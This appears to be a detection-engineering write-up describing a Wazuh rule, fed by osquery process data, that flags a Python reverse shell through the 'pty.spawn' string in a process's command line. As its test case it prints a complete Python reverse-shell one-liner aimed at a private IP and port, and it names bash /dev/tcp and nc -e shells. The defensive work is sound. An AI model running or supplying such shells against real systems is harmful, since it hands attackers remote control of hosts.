# Wazuh Correlation Rule: Detecting a Python Reverse Shell

**Category:** Detection Engineering / SIEM Correlation
**Tools:** Wazuh, osquery

## Scenario

Write a correlation rule for the Wazuh SIEM that detects execution of a
reverse shell. Any shell payload from
[revshells.com](https://www.revshells.com/) can be used as the test case.

## Approach

The first question was what data source to use as a signal for command
execution and process creation on a host. A recursive `ps -ao` pulled by
Wazuh itself was ruled out early — running that continuously from the
Wazuh agent is not a safe or scalable approach for process visibility.

Instead, the design assumes a realistic setup: alongside Wazuh, the
DevOps/Hosting team has also deployed **osquery** across the fleet — a
common pairing in practice, since osquery is purpose-built for exactly this
kind of continuous, structured system-state querying. Osquery is configured
to periodically query the `processes` table and write the results as JSON,
which the Wazuh agent then ingests and forwards to the manager for
correlation.

## Test Payload

A Python-based reverse shell was used as the test case:

```bash
export RHOST="192.168.1.109"; export RPORT=9001; python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("sh")'
```

The key artifact this leaves in the process table is the `pty.spawn("sh")`
call embedded in the process's `cmdline` — a low-frequency, high-signal
string in legitimate process lists.

## Detection Pipeline

1. **[`osquery.conf`](./osquery.conf)** — schedules a query against the
   `processes` table every 10 seconds, pulling `pid`, `name`, `path`,
   `cmdline`, and `start_time`.
2. **[`ossec-localfile.xml`](./ossec-localfile.xml)** — added to the Wazuh
   agent's `ossec.conf`, this tells the agent to read and forward osquery's
   JSON results log.
3. **[`local_rules.xml`](./local_rules.xml)** — the Wazuh manager rule that
   matches on the `columns.cmdline` field for the `pty.spawn` pattern
   characteristic of this payload, and tags matches with the
   `reverse_shell` group for downstream alerting/dashboarding.

The pipeline as a whole: **osquery polls the process table → writes JSON →
Wazuh agent forwards the log → Wazuh manager evaluates the correlation rule
→ alert fires.**

## Limitations

- **Polling interval:** a 10-second `interval` means very short-lived
  processes could exit before osquery's next poll and never appear in the
  log. A production deployment would need to weigh a shorter interval
  against the added query/log volume.
- **Payload specificity:** the rule matches the `pty.spawn` pattern used by
  this specific Python one-liner. It would not catch other shell styles
  (e.g. `bash -i >& /dev/tcp/...`, `nc -e`, PowerShell reverse shells)
  without additional rules targeting their respective command-line
  signatures.
- **Single-field matching:** the rule only inspects `cmdline`. Pairing it
  with network-connection telemetry (e.g. osquery's `process_open_sockets`
  table) would reduce false negatives from renamed or wrapped binaries and
  add a second, independent signal for the same behavior.